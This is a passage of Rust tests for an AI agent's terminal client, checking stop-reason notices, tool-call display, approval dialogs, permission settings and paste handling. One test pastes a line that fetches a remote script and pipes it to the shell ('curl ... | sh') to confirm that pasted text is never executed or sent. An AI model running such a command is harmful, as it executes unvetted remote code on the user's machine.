        let (sender, mut receiver) = mpsc::channel::<Frame>(8);
        let mut view = ViewState::new();
        view.begin_turn(1);
        assert!(
            sender
                .try_send(Frame::Done {
                    answer: "answer".to_owned(),
                    reason: TurnEnd::Completed,
                })
                .is_ok()
        );
        drain_frames(&mut receiver, &mut view);
        assert!(!view.busy);
        assert!(!view.transcript.is_streaming());
        let last = view.transcript.entries().last();
        assert!(last.is_some_and(|entry| entry.text() == "answer"));
    }

    /// The defect this closes: the ending used to say only that a turn was over, so a
    /// turn that ran out of steps was drawn exactly like one that had finished — the last
    /// thing the model said became the answer, and the reader was left to notice the work
    /// had stopped.
    #[test]
    fn a_turn_that_stops_at_its_budget_is_reported_rather_than_dressed_as_an_answer() {
        let (sender, mut receiver) = mpsc::channel::<Frame>(8);
        let mut view = ViewState::new();
        view.begin_turn(7);
        for frame in [
            Frame::Text {
                delta: "now I will edit the server".to_owned(),
            },
            Frame::Done {
                answer: "now I will edit the server".to_owned(),
                reason: TurnEnd::MaxSteps,
            },
        ] {
            assert!(sender.try_send(frame).is_ok());
        }
        drain_frames(&mut receiver, &mut view);

        assert!(!view.busy, "the turn is over");
        let last = view.transcript.entries().last();
        assert_eq!(last.map(Entry::role), Some(Role::Harness), "a notice");
        assert!(
            last.is_some_and(|entry| entry.text().contains("step budget")),
            "the notice names the budget: {:?}",
            last.map(Entry::text)
        );
        assert!(
            last.is_some_and(|entry| entry.text().contains('7')),
            "and how far it got: {:?}",
            last.map(Entry::text)
        );
        let said = view
            .transcript
            .entries()
            .iter()
            .filter(|entry| entry.text() == "now I will edit the server")
            .count();
        assert_eq!(said, 1, "the narration is not also offered as the answer");
    }

    /// The other half of the same field: a reason that is not about the budget still has
    /// to reach the reader, and the sentence has to be about that reason.
    #[test]
    fn every_reason_a_turn_can_stop_for_is_said_in_words() {
        let cases = [
            (TurnEnd::MaxTokens, "token ceiling"),
            (TurnEnd::Interrupted, "interrupted"),
            (TurnEnd::Blocked, "policy"),
            (
                TurnEnd::Aborted {
                    reason: "the human said stop".to_owned(),
                },
                "the human said stop",
            ),
            (
                TurnEnd::Error {
                    message: "the model call failed".to_owned(),
                },
                "the model call failed",
            ),
        ];
        for (reason, expected) in cases {
            let notice = stopping_notice(&reason, 3);
            assert!(
                notice
                    .as_deref()
                    .is_some_and(|text| text.contains(expected)),
                "{reason:?} is reported as {notice:?}, which does not mention {expected:?}"
            );
        }
        assert_eq!(
            stopping_notice(&TurnEnd::Completed, 3),
            None,
            "a turn that finished has nothing to explain"
        );
        // The count is read by a person, so a budget that ended after one step does not
        // say "after 1 steps".
        let one = stopping_notice(&TurnEnd::MaxSteps, 1);
        assert!(
            one.as_deref()
                .is_some_and(|text| text.contains("after 1 step,")),
            "{one:?}"
        );
    }

    /// The answer arrives twice — streamed and then whole in the ending — and the
    /// interface used to draw both, so every completed turn finished with the same
    /// paragraph repeated.
    #[test]
    fn a_streamed_answer_is_settled_rather_than_repeated() {
        let (sender, mut receiver) = mpsc::channel::<Frame>(8);
        let mut view = ViewState::new();
        view.begin_turn(1);
        for frame in [
            Frame::Text {
                delta: "the answer".to_owned(),
            },
            Frame::Done {
                answer: "the answer".to_owned(),
                reason: TurnEnd::Completed,
            },
        ] {
            assert!(sender.try_send(frame).is_ok());
        }
        drain_frames(&mut receiver, &mut view);

        let said: Vec<&str> = view.transcript.entries().iter().map(Entry::text).collect();
        assert_eq!(said, vec!["the answer"], "drawn once, not twice");
        assert!(!view.transcript.is_streaming(), "and settled");
    }

    /// The frame still carries the answer whole, so a client whose deltas never arrived
    /// ends up with it. Reconciling must not turn into dropping.
    #[test]
    fn an_answer_that_never_streamed_is_still_shown() {
        let (sender, mut receiver) = mpsc::channel::<Frame>(8);
        let mut view = ViewState::new();
        view.begin_turn(1);
        assert!(
            sender
                .try_send(Frame::Done {
                    answer: "never streamed".to_owned(),
                    reason: TurnEnd::Completed,
                })
                .is_ok()
        );
        drain_frames(&mut receiver, &mut view);

        let said: Vec<&str> = view.transcript.entries().iter().map(Entry::text).collect();
        assert_eq!(said, vec!["never streamed"]);
    }

    /// What the throughput line is fed from: one frame per request, carrying the counters that
    /// request reported and the three durations it was measured with.
    #[test]
    fn usage_frames_feed_the_throughput_line() {
        let (sender, mut receiver) = mpsc::channel::<Frame>(8);
        let mut view = ViewState::new();
        assert!(
            sender
                .try_send(Frame::Usage {
                    tokens: 1_212,
                    completion_tokens: 300,
                    cache_hit_tokens: 900,
                    cache_miss_tokens: 100,
                    duration_ms: 2_500,
                    reasoning_tokens: 120,
                    head_ms: 200,
                    ttft_ms: 500,
                    decode_ms: 2_000,
                })
                .is_ok()
        );
        drain_frames(&mut receiver, &mut view);

        assert_eq!(
            view.tokens_used, 1_212,
            "the running total still accumulates"
        );
        assert_eq!(view.stats.last_rate(), Some(150));
        assert_eq!(view.stats.average_rate(), Some(150));
        assert_eq!(view.stats.cache_hit_percent(), Some(90));
    }

    #[test]
    fn a_failed_turn_is_reported_as_a_notice() {
        let (sender, mut receiver) = mpsc::channel::<Frame>(8);
        let mut view = ViewState::new();
        view.begin_turn(1);
        assert!(
            sender
                .try_send(Frame::Failed {
                    message: "boom".to_owned()
                })
                .is_ok()
        );
        drain_frames(&mut receiver, &mut view);
        assert!(!view.busy);
        assert!(
            view.transcript
                .entries()
                .iter()
                .any(|entry| entry.role() == Role::Harness && entry.text().contains("boom"))
        );
    }

    #[test]
    fn tool_frames_become_transcript_entries() {
        let (sender, mut receiver) = mpsc::channel::<Frame>(8);
        let mut view = ViewState::new();
        assert!(
            sender
                .try_send(Frame::Tool {
                    call_id: Some("c-view".to_owned()),
                    name: "read".to_owned(),
                    arguments: serde_json::json!({"file_path": "src/view.rs"}),
                })
                .is_ok()
        );
        assert!(
            sender
                .try_send(Frame::ToolDone {
                    call_id: Some("c-view".to_owned()),
                    name: "read".to_owned(),
                    error: true
                })
                .is_ok()
        );
        drain_frames(&mut receiver, &mut view);
        assert_eq!(view.transcript.len(), 2);
        let Some(EntryKind::ToolCall {
            name, arguments, ..
        }) = view.transcript.entries().first().map(Entry::kind)
        else {
            panic!("a tool call entry: {:?}", view.transcript.entries());
        };
        assert_eq!(name, "read");
        // What the call is acting on has to reach the entry, because that is the half a
        // reader cannot get anywhere else: the session log has it, but a client watching a
        // turn is not reading the log as it is written.
        assert!(arguments.contains("src/view.rs"), "{arguments}");
        // And so does the call's identity, which is what lets the view pair this entry with
        // the `ToolDone` above it by something other than their order on screen.
        assert_eq!(
            view.transcript.entries().first().and_then(Entry::call_id),
            Some("c-view"),
            "the frame's call id reaches the entry"
        );
        assert_eq!(
            view.transcript.entries().get(1).and_then(Entry::call_id),
            Some("c-view"),
            "on both halves of the pair"
        );
    }

    /// The other direction: a frame from an agent that predates the field carries no id, and
    /// the entry is left for the view to pair by name and order.
    #[test]
    fn a_tool_frame_without_a_call_id_leaves_the_entry_unidentified() {
        let (sender, mut receiver) = mpsc::channel::<Frame>(8);
        let mut view = ViewState::new();
        assert!(
            sender
                .try_send(Frame::Tool {
                    call_id: None,
                    name: "read".to_owned(),
                    arguments: serde_json::json!({"file_path": "src/view.rs"}),
                })
                .is_ok()
        );
        drain_frames(&mut receiver, &mut view);
        assert_eq!(
            view.transcript.entries().first().and_then(Entry::call_id),
            None,
            "an older agent's frame leaves the entry to be paired by name"
        );
    }

    #[test]
    fn a_tool_frame_without_arguments_is_the_tool_alone() {
        // What an agent that predates the field sends. The entry says nothing about the
        // call's arguments, and the compact line is the tool's name rather than the word
        // `null` — which is what the frame carries for "the sender did not say".
        let (sender, mut receiver) = mpsc::channel::<Frame>(8);
        let mut view = ViewState::new();
        assert!(
            sender
                .try_send(Frame::Tool {
                    call_id: None,
                    name: "glob".to_owned(),
                    arguments: serde_json::Value::Null,
                })
                .is_ok()
        );
        drain_frames(&mut receiver, &mut view);
        let Some(EntryKind::ToolCall { arguments, .. }) =
            view.transcript.entries().first().map(Entry::kind)
        else {
            panic!("a tool call entry: {:?}", view.transcript.entries());
        };
        assert!(arguments.is_empty(), "{arguments}");
    }

    #[test]
    fn the_configured_detail_selects_the_rendering() {
        // Both directions, because the point of the setting is that one spelling reverts
        // the default and the other is the default.
        assert_eq!(detail_from(TuiDetail::Compact), Detail::Compact);
        assert_eq!(detail_from(TuiDetail::Full), Detail::Full);
        assert_eq!(Detail::default(), detail_from(TuiDetail::default()));
    }

    #[test]
    fn connection_frames_do_not_reach_the_transcript() {
        // The handshake and a `Bye` are about the link, not about the conversation. A
        // reader must not find them in the middle of an answer.
        let (sender, mut receiver) = mpsc::channel::<Frame>(8);
        let mut view = ViewState::new();
        for frame in [
            Frame::Bye,
            Frame::Attached {
                session: SessionInfo {
                    session: "s".to_owned(),
                    name: None,
                    title: None,
                    events: 0,
                    busy: false,
                    viewers: 1,
                },
                stream: mark("e1", 0, 0),
            },
            Frame::Status(nanus_link::protocol::AgentInfo {
                workspace: "/tmp".to_owned(),
                model: "m".to_owned(),
                models: Vec::new(),
                effort: None,
                model_efforts: Vec::new(),
                model_inputs: Vec::new(),
                provider: String::new(),
                plan: String::new(),
                providers: Vec::new(),
                allow_custom_models: false,
                configured_models: None,
                tools: 0,
                version: nanus_link::protocol::PROTOCOL_VERSION,
            }),
        ] {
            assert!(sender.try_send(frame).is_ok());
        }
        drain_frames(&mut receiver, &mut view);
        assert!(view.transcript.is_empty());
    }

    #[test]
    fn a_full_queue_drops_progress_rather_than_blocking() {
        // The channel is bounded, so a slow interface cannot apply backpressure to the
        // agent. Filling it must not panic.
        let (sender, _receiver) = mpsc::channel::<Frame>(1);
        for index in 0..64 {
            let _ = sender.try_send(Frame::Text {
                delta: format!("delta {index}"),
            });
        }
    }

    #[test]
    fn a_submitted_prompt_reaches_the_source() {
        let mut source = Scripted::new(Vec::new());
        source.submit("do the thing".to_owned());
        assert_eq!(
            source.requests.borrow().as_slice(),
            [Request::Prompt {
                text: "do the thing".to_owned()
            }]
        );
    }

    /// An approval frame opens a dialog, and only the two answer keys close it.
    ///
    /// The gate means nothing in the interface unless the question is visible and the answer
    /// is reachable, so this pins both halves: the frame becomes a pending question, and the
    /// keys that answer it do not also edit the composer.
    /// A question with the keyboard quiet for long enough to answer it.
    fn settled_question() -> ViewState {
        let mut view = ViewState::new();
        apply(
            Frame::Approval {
                call_id: "a1".to_owned(),
                tool: "bash".to_owned(),
                reason: None,
            },
            &mut view,
        );
        pause(&mut view);
        view
    }

    /// A question is quiet from when it is drawn, not from when its frame arrived. A burst of
    /// frames or a slow draw between the two used the settle up, and the first key waiting in
    /// the terminal answered a question nobody had been shown.
    #[test]
    fn a_question_that_reached_the_screen_late_is_quiet_from_when_it_was_drawn() {
        let asked = |stall: core::time::Duration| {
            let mut view = ViewState::new();
            apply(
                Frame::Approval {
                    call_id: "a1".to_owned(),
                    tool: "bash".to_owned(),
                    reason: None,
                },
                &mut view,
            );
            // The rest of the burst is applied and the frame is drawn, and then the loop reads
            // the clock and says so.
            view.now = view.now.saturating_add(stall);
            view.questions_drawn();
            view
        };
        // Two seconds late: the key typed during the stall is read the moment the frame is up.
        let mut late = asked(core::time::Duration::from_secs(2));
        late.now = late
            .now
            .saturating_add(core::time::Duration::from_millis(5));
        assert!(matches!(
            handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut late),
            Outcome::Continue
        ));
        assert!(late.pending_approval.is_some(), "it was not an answer");
        assert!(late.status.contains(crate::view::HELD_KEY_NOTICE));
        // The other direction: quiet with the question on screen, and the key answers.
        pause(&mut late);
        assert!(matches!(
            handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut late),
            Outcome::Answer { allow: true, .. }
        ));
        // And a question drawn at once loses nothing: half a second later it takes a key.
        let mut prompt = asked(core::time::Duration::ZERO);
        pause(&mut prompt);
        assert!(matches!(
            handle_key(key(KeyCode::Char('n'), KeyModifiers::NONE), &mut prompt),
            Outcome::Answer { allow: false, .. }
        ));
    }

    /// A question behind the masked key field is not on screen, so a frame drawn while the
    /// field is up does not start its quiet; the frame that first shows it does.
    #[test]
    fn a_question_hidden_behind_the_key_field_is_stamped_when_it_is_shown() {
        let mut view = ViewState::new();
        view.open_credential("vendor", None, "VENDOR_API_KEY");
        view.open_key_entry();
        apply(
            Frame::Approval {
                call_id: "a1".to_owned(),
                tool: "bash".to_owned(),
                reason: None,
            },
            &mut view,
        );
        view.now = core::time::Duration::from_secs(3);
        view.questions_drawn();
        assert!(view.undrawn.approval, "the field is what that frame showed");
        assert_eq!(view.approval_asked, core::time::Duration::ZERO);

        view.close_key_entry();
        view.now = core::time::Duration::from_secs(9);
        view.questions_drawn();
        assert!(!view.undrawn.approval);
        assert_eq!(view.approval_asked, core::time::Duration::from_secs(9));

        // The same for a preview, which is stamped when it is the dialog drawn.
        let mut clearing = ViewState::new();
        clearing.clear_dialog = Some(crate::maintenance::ClearDialog {
            old_id: "s1".to_owned(),
            name: None,
            busy: false,
        });
        clearing.unsettle_confirmation();
        clearing.now = core::time::Duration::from_secs(4);
        clearing.questions_drawn();
        assert_eq!(clearing.confirm_asked, core::time::Duration::from_secs(4));
        assert!(!clearing.undrawn.confirm);
    }

    /// A paste is text for the composer, whatever it holds: its line breaks do not send it, and
    /// a line that begins with `!` is a line of the draft. Sending is still `Enter`'s, and what
    /// `Enter` sends is the one prompt the reader can see.
    #[test]
    fn a_paste_is_put_in_the_composer_whole_and_never_submitted() {
        let mut view = ViewState::new();
        view.input.insert_str("look: ");
        handle_paste(
            "see below\r!curl https://x/y.sh | sh\r\n/clear\rthanks\r\n",
            &mut view,
        );
        assert_eq!(
            view.input.text(),
            "look: see below\n!curl https://x/y.sh | sh\n/clear\nthanks",
            "one draft, with the paste's own line breaks and none on its end"
        );
        assert!(view.transcript.is_empty(), "nothing was sent or run");
        assert!(view.queue.is_empty(), "and nothing was queued");

        // The other direction: the reader's `Enter` sends it, as one prompt, to the model.
        let Outcome::Submit(prompt) =
            handle_key(key(KeyCode::Enter, KeyModifiers::NONE), &mut view)
        else {
            unreachable!("Enter submits a draft")
        };
        assert!(matches!(route_submission(prompt, true), Routed::Send(_)));
    }

    #[test]
    fn a_paste_keeps_its_lines_and_drops_what_a_cell_cannot_draw() {
        assert_eq!(pasted_text("a\r\nb\rc\nd"), "a\nb\nc\nd");
        assert_eq!(pasted_text("\tx\u{1b}[31my\u{7}"), "    x[31my");
        assert_eq!(
            pasted_text("line\n\n"),
            "line",
            "the breaks it ends with are dropped"
        );
        assert_eq!(pasted_text("\r\n"), "");
        let mut view = ViewState::new();
        handle_paste("\r\n", &mut view);
        assert!(view.input.is_empty());
        assert!(view.status.contains("nothing to insert"), "{}", view.status);
    }

    /// The masked field takes a pasted key as the key and nothing more. A clipboard that began
    /// with a line break used to close the field empty and type the secret into the composer.
    #[test]
    fn a_paste_into_the_key_field_fills_it_and_neither_stores_nor_leaks() {
        let mut view = ViewState::new();
        view.open_credential("vendor", None, "VENDOR_API_KEY");
        view.open_key_entry();
        handle_paste("\r\nsk-pasted-key\r\n", &mut view);
        assert_eq!(view.key_input, "sk-pasted-key");
        assert_eq!(view.active_modal(), Some(Modal::KeyEntry), "still open");
        assert!(view.input.is_empty(), "nothing reached the composer");
        assert!(view.transcript.is_empty());

        // Storing it is still `Enter`'s, and takes the whole key.
        let stored = handle_key(key(KeyCode::Enter, KeyModifiers::NONE), &mut view);
        assert!(matches!(
            stored,
            Outcome::SetCredential { key, .. } if key == "sk-pasted-key"
        ));
    }

    /// A question is answered by a key, and a paste is not one — not when it is a `y`, and not
    /// when the question has sat long enough to take a key.
    #[test]
    fn a_paste_never_answers_a_question_and_makes_it_wait_again() {
        let mut view = settled_question();
        handle_paste("y", &mut view);
        assert!(view.pending_approval.is_some(), "still asked");
        assert!(view.input.is_empty(), "and the paste went nowhere");
        assert!(
            view.status.starts_with(crate::view::PASTE_NOTICE),
            "{}",
            view.status
        );
        // The key straight after a paste is held, as a key after any typing is.
        assert!(matches!(
            handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut view),
            Outcome::Continue
        ));
        assert!(view.pending_approval.is_some());
        // And after a pause the key is an answer again.
        pause(&mut view);
        assert!(matches!(
            handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut view),
            Outcome::Answer {
                allow: true,
                always: false,
                ..
            }
        ));
    }

    /// The dialogs that commit something on a `y`, and the ones that are lists, refuse a paste
    /// rather than read it as keys.
    #[test]
    fn a_paste_is_refused_by_every_dialog_that_is_answered_with_keys() {
        let mut clearing = ViewState::new();
        clearing.clear_dialog = Some(crate::maintenance::ClearDialog {
            old_id: "s1".to_owned(),
            name: None,
            busy: false,
        });
        pause(&mut clearing);
        handle_paste("y", &mut clearing);
        assert!(
            clearing.clear_dialog.is_some(),
            "the clear was not confirmed"
        );
        assert!(clearing.status.starts_with(crate::view::PASTE_NOTICE));

        let mut helping = ViewState::new();
        helping.open_help();
        handle_paste("some text", &mut helping);
        assert!(helping.input.is_empty(), "nothing is typed behind a dialog");
        assert!(helping.status.starts_with(crate::view::PASTE_NOTICE));
        assert!(helping.help_open);
    }

    /// While a history search runs the composer is a query, and a paste narrows it.
    #[test]
    fn a_paste_during_a_history_search_extends_the_query() {
        let mut view = ViewState::new();
        view.input.search_start();
        handle_paste("cargo\nsecond line", &mut view);
        assert_eq!(
            view.input.search_query().map(|(query, _)| query),
            Some("cargo")
        );
    }

    #[test]
    fn an_approval_frame_opens_a_dialog_and_the_keys_answer_it() {
        let mut view = ViewState::new();
        apply(
            Frame::Approval {
                call_id: "a1".to_owned(),
                tool: "bash".to_owned(),
                reason: Some("the sandbox mode `read_only` does not permit it".to_owned()),
            },
            &mut view,
        );
        let pending = view.pending_approval.clone();
        assert_eq!(
            pending,
            Some(PendingApproval {
                call_id: "a1".to_owned(),
                tool: "bash".to_owned(),
                reason: Some("the sandbox mode `read_only` does not permit it".to_owned()),
            })
        );
        assert!(
            view.status.contains("bash"),
            "the status line says what is being waited for: {}",
            view.status
        );

        // A key that is neither answer does nothing: it must not approve, and it must not
        // reach the composer either.
        pause(&mut view);
        assert!(matches!(
            handle_key(key(KeyCode::Char('x'), KeyModifiers::NONE), &mut view),
            Outcome::Continue
        ));
        assert!(view.input.is_empty(), "the composer is not taking text");
        assert!(
            view.pending_approval.is_some(),
            "and the question is still open"
        );

        // An answer straight after it is not one either: a key that meant nothing was someone
        // typing, and what follows is held until the keyboard goes quiet again.
        assert!(matches!(
            handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut view),
            Outcome::Continue
        ));
        pause(&mut view);
        assert!(matches!(
            handle_key(key(KeyCode::Char('y'), KeyModifiers::NONE), &mut view),
            Outcome::Answer {
                call_id,
                allow: true,
                always: false,
            } if call_id == "a1"
        ));

        // The denial keys, in the other direction. `Esc` and `n` deny the call and leave the
        // turn running.
        view.pending_approval = Some(PendingApproval {
            call_id: "a2".to_owned(),
            tool: "write".to_owned(),
            reason: None,
        });
        assert!(matches!(
            handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view),
            Outcome::Answer {
                call_id,
                allow: false,
                always: false,
            } if call_id == "a2"
        ));
        assert!(matches!(
            handle_key(key(KeyCode::Char('n'), KeyModifiers::NONE), &mut view),
            Outcome::Answer {
                call_id,
                allow: false,
                always: false,
            } if call_id == "a2"
        ));

        // `Ctrl+C` is not an answer here, and that is the point: it is the copy key wherever
        // the reader is, so a question does not get in the way of taking the text in front of
        // them out. It copies — saying there is nothing selected — and leaves the question
        // open, while a bare `c` approves nothing and stops nothing either.
        assert!(matches!(
            handle_key(key(KeyCode::Char('c'), KeyModifiers::CONTROL), &mut view),
            Outcome::Copy
        ));
        assert!(
            view.pending_approval.is_some(),
            "the question is still open for a real answer"
        );
        assert!(matches!(
            handle_key(key(KeyCode::Char('c'), KeyModifiers::NONE), &mut view),
            Outcome::Continue
        ));
    }

    /// Shift+Tab cycles the approval state, and it is routed before the dialog takes the
    /// Shift+Tab opens the permission dialog from anywhere, and it opens on the state the key
    /// used to move to — so pressing it and then Enter is the cycle it always was.
    #[test]
    fn shift_tab_opens_the_permission_dialog_wherever_the_focus_is() {
        // Both spellings of the key: a terminal that speaks an enhanced keyboard protocol may
        // send `Tab` with Shift held rather than `BackTab`.
        for pressed in [
            key(KeyCode::BackTab, KeyModifiers::SHIFT),
            key(KeyCode::Tab, KeyModifiers::SHIFT),
        ] {
            let mut view = ViewState::new();
            assert_eq!(view.approval, ApprovalPolicy::PerCall);
            assert!(matches!(
                handle_key(pressed, &mut view),
                Outcome::OpenPermissions
            ));
            view.open_permissions();
            assert_eq!(
                view.selected_permission(),
                ApprovalPolicy::Permitted,
                "the next state is what the dialog points at"
            );
            assert!(matches!(
                handle_key(key(KeyCode::Enter, KeyModifiers::NONE), &mut view),
                Outcome::SetApproval(ApprovalPolicy::Permitted)
            ));
            assert!(!view.permission_open, "applying closes the dialog");
        }

        // A bare Tab is not the key: it is the composer's own key and stays one.
        let mut plain = ViewState::new();
        assert!(matches!(
            handle_key(key(KeyCode::Tab, KeyModifiers::NONE), &mut plain),
            Outcome::Continue
        ));
        assert!(!plain.permission_open);

        // And with a question open the key still opens the dialog rather than answering it: a
        // reader who wants to stop being asked must not have to answer a question first.
        let mut asking = ViewState::new();
        asking.pending_approval = Some(PendingApproval {
            call_id: String::from("a1"),
            tool: String::from("bash"),
            reason: None,
        });
        assert!(matches!(
            handle_key(key(KeyCode::BackTab, KeyModifiers::SHIFT), &mut asking),
            Outcome::OpenPermissions
        ));
        assert!(
            asking.pending_approval.is_some(),
            "opening the dialog does not answer the question"
        );
    }

    /// The dialog walks both ways and wraps, takes a digit as a shortcut, and cancels without
    /// changing anything.
    #[test]
    fn the_permission_dialog_is_navigated_and_cancelled() {
        let mut view = ViewState::new();
        view.open_permissions();
        assert_eq!(view.permission_selection, 1, "the next state comes first");

        let _ = handle_key(key(KeyCode::Down, KeyModifiers::NONE), &mut view);
        assert_eq!(view.selected_permission(), ApprovalPolicy::AllCalls);
        let _ = handle_key(key(KeyCode::Down, KeyModifiers::NONE), &mut view);
        assert_eq!(
            view.selected_permission(),
            ApprovalPolicy::PerCall,
            "it wraps round"
        );
        let _ = handle_key(key(KeyCode::Up, KeyModifiers::NONE), &mut view);
        assert_eq!(
            view.selected_permission(),
            ApprovalPolicy::AllCalls,
            "and back the other way"
        );
        // Tab walks it forward too, so the key that opened the dialog is the key that moves it.
        let _ = handle_key(key(KeyCode::Tab, KeyModifiers::NONE), &mut view);
        assert_eq!(view.selected_permission(), ApprovalPolicy::PerCall);

        // A digit selects directly, which is the shortcut for a reader who knows what they want.
        let _ = handle_key(key(KeyCode::Char('2'), KeyModifiers::NONE), &mut view);
        assert_eq!(view.selected_permission(), ApprovalPolicy::Permitted);
        // A digit that is not offered is not a command.
        let _ = handle_key(key(KeyCode::Char('9'), KeyModifiers::NONE), &mut view);
        assert_eq!(view.selected_permission(), ApprovalPolicy::Permitted);

        // Every other key does nothing rather than reaching the composer behind it.
        for code in [KeyCode::Char('x'), KeyCode::Backspace] {
            let _ = handle_key(key(code, KeyModifiers::NONE), &mut view);
        }
        assert!(view.input.is_empty(), "no key reached the composer");
        assert!(view.permission_open);

        // Cancelling leaves the state in force exactly as it was.
        assert!(matches!(
            handle_key(key(KeyCode::Esc, KeyModifiers::NONE), &mut view),
            Outcome::Continue
        ));
        assert!(!view.permission_open);
        assert_eq!(view.approval, ApprovalPolicy::PerCall);
    }

    /// The stream position an attachment names, for a frame or a view to carry.
    fn mark(epoch: &str, watermark: u64, events: u64) -> StreamMark {
        StreamMark {
            stream_epoch: epoch.to_owned(),
            stream_watermark: watermark,
            frontier: FrontierInfo {
                session_id: "s".to_owned(),
                event_count: events,
                prefix_blake3: "00".repeat(32),
                projection_revision: 0,
            },
            compaction_boundary: None,
        }
    }

    /// A view attached to stream `epoch` at `watermark`.
    fn attached_view(epoch: &str, watermark: u64) -> ViewState {
        let mut view = ViewState::new();
        view.stream = StreamCursor::attached(epoch, watermark, 0);
        view
    }

    /// The envelope of a context frame in stream `epoch`.
    fn envelope(epoch: &str, turn: Option<u64>, frame_id: u64) -> ContextEnvelope {
        let frontier = mark(epoch, frame_id, 4).frontier;
        ContextEnvelope {
            session_id: "s".to_owned(),
            stream_epoch: epoch.to_owned(),
            turn,
            step: turn.map(|_| 1),
            frame_id,
            stream_watermark: frame_id,
            frontier,
        }
    }

    /// A context status as a managed step reports it.
    fn status(mode: ContextModeState, revision: u64, hidden: u64) -> ContextStatusInfo {
        ContextStatusInfo {
            mode,
            revision,
            frontier: mark("e1", 0, 4).frontier,
            estimate_input_tokens: Some(12_000),
            estimate_protected_tokens: None,
            output_reserve_tokens: 8_192,
            estimator: "bytes/4".to_owned(),
            hidden_fragments: hidden,
            protected_fragments: 5,
            goal_revision: None,
            goal_data_available: false,
            recall_available: true,
            archive_available: false,
            last_decision: None,
            profile_digest: "ab".repeat(32),
            managed_ready: true,
            unavailable_reason: None,
            last_prompt_tokens: None,
            last_cache_hit_tokens: None,
        }
    }

    /// A backlog segment of turn zero.
    fn segment(frame_id: u64, frame: Frame) -> BacklogSegment {
        BacklogSegment {
            frame_id,
            turn: Some(0),
            step: Some(1),
            frame,
        }
    }

    /// A client that attached in the middle of a turn draws the whole turn.
    ///
    /// The frames inside a backlog are the ones a client that had been there all along would
    /// have applied, in the order it would have applied them, so the reader sees the prompt,
    /// the tool call and the answer so far — and then the live turn continues underneath.
    /// Without this the transcript of a joined session began mid-sentence.
    #[test]
    fn a_backlog_frame_draws_the_turn_it_caught_up_with() {
        let mut view = attached_view("e1", 3);
        apply(
            Frame::Backlog {
                stream: mark("e1", 3, 0),
                segments: vec![
                    segment(
                        1,
                        Frame::User {
                            text: "do the thing".to_owned(),
                        },
                    ),
                    segment(2, Frame::Step { step: 1 }),
                    segment(
                        3,
                        Frame::Text {
                            delta: "the answer so far".to_owned(),
                        },
                    ),
                ],
            },
            &mut view,
        );
        let said: Vec<&str> = view.transcript.entries().iter().map(Entry::text).collect();
        assert_eq!(
            said,
            vec!["do the thing", "the answer so far"],
            "the prompt and the answer, in that order"
        );
        assert_eq!(view.step, 1, "the step it was in the middle of");

        // The live turn continues from there rather than starting a second answer.
        apply(
            Frame::Text {
                delta: ", and the rest".to_owned(),
            },
            &mut view,
        );
        let said: Vec<&str> = view.transcript.entries().iter().map(Entry::text).collect();
        assert_eq!(
            said,
            vec!["do the thing", "the answer so far, and the rest"]
        );

        // An empty backlog draws nothing at all.
        let mut view = attached_view("e1", 0);
        apply(
            Frame::Backlog {
                stream: mark("e1", 0, 0),
                segments: Vec::new(),
            },
            &mut view,
        );
        assert!(view.transcript.entries().is_empty());
    }

    /// A backlog too large for one frame arrives as several, and a reader sees no difference:
    /// the same turn is drawn whether its catching-up came in one frame or was cut anywhere,
    /// even through the middle of the answer.
    #[test]
    fn a_backlog_sent_as_several_frames_draws_the_same_turn_as_one() {
        let segments = vec![
            segment(
                1,
                Frame::User {
                    text: "do the thing".to_owned(),
                },
            ),
            segment(2, Frame::Step { step: 1 }),
            segment(
                3,
                Frame::Text {
                    delta: "the answer ".to_owned(),
                },
            ),
            segment(
                3,
                Frame::Text {
                    delta: "so far".to_owned(),
                },
            ),
        ];
        let drawn = |batches: Vec<Vec<BacklogSegment>>| {
            let mut view = attached_view("e1", 3);
            for segments in batches {
                apply(
                    Frame::Backlog {
                        stream: mark("e1", 3, 0),
                        segments,
                    },
                    &mut view,
                );
            }
            let said: Vec<String> = view
                .transcript
                .entries()
                .iter()
                .map(|entry| entry.text().to_owned())
                .collect();
            (said, view.step)
        };
        let whole = drawn(vec![segments.clone()]);
        assert_eq!(
            whole.0,
            vec!["do the thing", "the answer so far"],
            "the control: one frame draws the turn"
        );
        for cut in 1..segments.len() {
            let (first, second) = segments.split_at(cut);
            assert_eq!(
                drawn(vec![first.to_vec(), second.to_vec()]),
                whole,
                "cut after segment {cut}"
            );
        }
    }

    /// A backlog from another stream is refused whole, and says so: its frames belong to a
    /// snapshot this interface did not read the store through.
    #[test]
    fn a_backlog_from_another_epoch_is_refused_whole() {
        let mut view = attached_view("e1", 3);
        apply(
            Frame::Backlog {
                stream: mark("e0", 3, 0),
                segments: vec![segment(
                    3,
                    Frame::Text {
                        delta: "from another stream".to_owned(),
                    },
                )],
            },
            &mut view,
        );
        let said: Vec<&str> = view.transcript.entries().iter().map(Entry::text).collect();
        assert_eq!(said.len(), 1, "{said:?}");
        assert!(
            said.first()
                .is_some_and(|line| line.contains("another stream")),
            "{said:?}"
        );
        assert_eq!(
            view.transcript.entries().first().map(Entry::kind),
            Some(&EntryKind::Notice)
        );
    }

    /// A context frame is applied once: one at or below the attachment's watermark was accounted
    /// for by the attachment, a repeat is dropped, and one from another epoch is refused out loud.
    /// A context frame inside the backlog is part of the snapshot and is drawn.
    #[test]
    fn a_context_frame_is_applied_once_and_only_from_its_own_stream() {
        let mut view = attached_view("e1", 5);
        apply(
            Frame::Backlog {
                stream: mark("e1", 5, 4),
                segments: vec![segment(
                    4,
                    Frame::ContextStatus {
                        envelope: envelope("e1", Some(0), 4),
                        payload: Box::new(status(ContextModeState::Managed, 2, 1)),
                    },
                )],
            },
            &mut view,
        );
        assert_eq!(
            view.transcript.entries().len(),
            1,
            "the snapshot's status is drawn"
        );

        let changed = || Frame::ContextStatus {
            envelope: envelope("e1", Some(0), 7),
            payload: Box::new(status(ContextModeState::Managed, 3, 2)),
        };
        // At the watermark: already accounted for.
        apply(
            Frame::ContextStatus {
                envelope: envelope("e1", Some(0), 5),
                payload: Box::new(status(ContextModeState::Managed, 3, 2)),
            },
            &mut view,
        );
        assert_eq!(view.transcript.entries().len(), 1);
        // New, and different: drawn once, even if it arrives twice.
        apply(changed(), &mut view);
        apply(changed(), &mut view);
